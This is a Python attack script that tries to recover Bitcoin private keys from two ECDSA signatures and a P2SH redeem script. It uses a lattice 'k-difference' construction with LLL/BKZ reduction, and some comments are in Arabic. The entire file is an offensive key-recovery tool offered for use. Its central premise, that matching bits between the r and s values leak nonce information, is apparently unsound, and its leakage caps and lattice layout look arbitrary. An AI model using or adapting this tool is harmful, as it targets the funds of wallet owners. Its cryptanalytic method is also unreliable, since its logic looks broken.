#!/usr/bin/env python3
# Clean & Fixed Lattice ECDSA k-difference Attack (2 sigs / P2SH)

import argparse, json, random
from fpylll import LLL, BKZ, IntegerMatrix
import ecdsa_lib


# --------------------------------------------------
# Utilities
# --------------------------------------------------

def int_to_bits(x, bits):
    return bin(x)[2:].zfill(bits)


def bitwise_similarity(a, b, bits):
    """
    يحسب عدد البتات المتطابقة في نفس الموضع (MSB → LSB)
    """
    ab = int_to_bits(a, bits)
    bb = int_to_bits(b, bits)

    same = [i for i in range(bits) if ab[i] == bb[i]]
    return len(same), same


def bitwise_segment_similarity(a, b, bits):
    """
    يقسم العدد إلى MSB / MID / LSB ويحسب التطابق بت‑بت
    """
    ab = int_to_bits(a, bits)
    bb = int_to_bits(b, bits)

    third = bits // 3
    segments = {
        "msb": (0, third),
        "mid": (third, 2 * third),
        "lsb": (2 * third, bits)
    }

    result = {}
    for name, (i, j) in segments.items():
        result[name] = sum(
            1 for x, y in zip(ab[i:j], bb[i:j]) if x == y
        )

    return result

def rs_similarity_effect(r1, r2, s1, s2, curve_bits):
    """
    حساب تشابه r و s بت‑بت في نفس الموضع (MSB / MID / LSB)
    مطابق تمامًا لأسلوب bitwise comparison
    """

    def split_and_count(a, b):
        ba = bin(a)[2:].zfill(curve_bits)
        bb = bin(b)[2:].zfill(curve_bits)

        third = curve_bits // 3

        msb = sum(1 for i in range(0, third) if ba[i] == bb[i])
        mid = sum(1 for i in range(third, 2 * third) if ba[i] == bb[i])
        lsb = sum(1 for i in range(2 * third, curve_bits) if ba[i] == bb[i])

        return msb, mid, lsb

    # ---- r similarity ----
    r_msb, r_mid, r_lsb = split_and_count(r1, r2)

    r_effective = (
        r_msb +
        r_lsb +
        (r_mid * 3) // 4
    )
    r_effective = min(r_effective, 170)

    # ---- s similarity ----
    s_msb, s_mid, s_lsb = split_and_count(s1, s2)

    s_effective = (
        s_msb +
        s_lsb +
        (s_mid // 2)
    )
    s_effective = min(s_effective, 140)

    total_effective = r_effective + s_effective

    return {
        "r": {
            "msb": r_msb,
            "mid": r_mid,
            "lsb": r_lsb,
            "effective": r_effective
        },
        "s": {
            "msb": s_msb,
            "mid": s_mid,
            "lsb": s_lsb,
            "effective": s_effective
        },
        "total": total_effective
    }
    
def reduce_lattice(B, block_size=None):
    if block_size is None:
        return LLL.reduction(B)

    try:
        par = BKZ.Param(
            block_size=block_size,
            strategies="default.json",
            auto_abort=False
        )
    except Exception as e:
        print(f"[!] BKZ strategy load failed ({e}) – fallback to plain BKZ")
        par = BKZ.Param(block_size=block_size, auto_abort=False)

    return BKZ.reduction(B, par)


def test_result(mat, pubkey, curve):
    n = ecdsa_lib.curve_n(curve)

    for row in mat:
        for x in row:
            d = abs(int(x)) % n
            if d == 0:
                continue
            if ecdsa_lib.privkey_to_pubkey(d, curve) == pubkey:
                return d
            d2 = (n - d) % n
            if ecdsa_lib.privkey_to_pubkey(d2, curve) == pubkey:
                return d2
    return 0


# --------------------------------------------------
# k-difference lattice
# --------------------------------------------------

def build_matrix_kdiff(sig1, sig2, curve, base_unknown_bits):
    n = ecdsa_lib.curve_n(curve)
    inv = ecdsa_lib.inverse_mod
    curve_bits = ecdsa_lib.curve_size(curve)

    r1, s1, z1 = sig1["r"], sig1["s"], sig1["z"]
    r2, s2, z2 = sig2["r"], sig2["s"], sig2["z"]

    # --------------------------------------------------
    # RS bitwise similarity (exact same-position bits)
    # --------------------------------------------------
    rs = rs_similarity_effect(r1, r2, s1, s2, curve_bits)

    r_effective = rs["r"]["effective"]
    s_effective = rs["s"]["effective"]

    total_leak = r_effective + s_effective
    total_leak = min(total_leak, base_unknown_bits - 1)

    unknown_bits = max(1, base_unknown_bits - total_leak)

    print(
        f"[leakage] "
        f"r(MSB={rs['r']['msb']}, MID={rs['r']['mid']}, LSB={rs['r']['lsb']})={r_effective} | "
        f"s(MSB={rs['s']['msb']}, MID={rs['s']['mid']}, LSB={rs['s']['lsb']})={s_effective} "
        f"→ unknown_bits={unknown_bits}"
    )

    # --------------------------------------------------
    # k-difference equations
    # --------------------------------------------------
    a = (r1 * inv(s1, n) - r2 * inv(s2, n)) % n
    b = (z2 * inv(s2, n) - z1 * inv(s1, n)) % n

    # --------------------------------------------------
    # Lattice matrix
    # --------------------------------------------------
    B = IntegerMatrix(3, 3)

    B[0, 0] = n
    B[1, 1] = n
    B[2, 2] = 1

    B[0, 2] = a
    B[1, 2] = b

    # |k1 - k2| < 2^unknown_bits
    B[2, 0] = 1 << unknown_bits

    return B


# --------------------------------------------------
# Bitcoin redeemScript parsing
# --------------------------------------------------

def extract_pubkeys_from_redeemscript(hexscript):
    s = bytes.fromhex(hexscript)
    pubs = []
    i = 0
    while i < len(s):
        l = s[i]
        if l in (33, 65) and i + 1 + l <= len(s):
            pubs.append(s[i+1:i+1+l])
            i += 1 + l
        else:
            i += 1
    return pubs


# --------------------------------------------------
# Main attack loop
# --------------------------------------------------

def loop_attack(sig1, sig2, pubkeys, curve, loops=300):
    delta_candidates = [1, 2, 3]
    bkz_blocks = [None, 20, 30]

    for i in range(1, loops + 1):
        print(f"\n=== LOOP {i}/{loops} ===")
        random.shuffle(delta_candidates)
        random.shuffle(bkz_blocks)
        random.shuffle(pubkeys)

        for Q in pubkeys:
            for ub in delta_candidates:
                print(f"[*] unknown_bits = {ub}")
                B0 = build_matrix_kdiff(sig1, sig2, curve, ub)

                for bs in bkz_blocks:
                    B = IntegerMatrix.from_matrix(B0)
                    reduce_lattice(B, bs)
                    d = test_result(B, Q, curve)
                    if d:
                        print("\n✅ PRIVATE KEY FOUND")
                        print("d =", hex(d))
                        return d

    print("\n❌ Attack finished – no key found")
    return 0


# --------------------------------------------------
# CLI
# --------------------------------------------------

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-i", "--input", required=True, help="JSON input file")
    args = ap.parse_args()

    with open(args.input) as f:
        data = json.load(f)

    curve = data["curve"]
    sigs = data["signatures"]
    redeem = data["redeem_script"]

    if len(sigs) != 2:
        print("❌ Exactly 2 signatures required")
        return

    for s in sigs:
        s["r"] = int(s["r"], 16)
        s["s"] = int(s["s"], 16)
        s["z"] = int(s["hash"], 16)

    sig1, sig2 = sigs

    pubs_raw = extract_pubkeys_from_redeemscript(redeem)
    pubkeys = []

    for p in pubs_raw:
        try:
            Q = ecdsa_lib.pubkey_bytes_to_point(p, curve)
            if ecdsa_lib.check_publickey(Q, curve):
                pubkeys.append(Q)
        except:
            pass

    if not pubkeys:
        print("❌ No valid pubkeys")
        return

    print(f"[+] {len(pubkeys)} pubkeys loaded")

    loop_attack(sig1, sig2, pubkeys, curve, loops=300)


if __name__ == "__main__":
    main()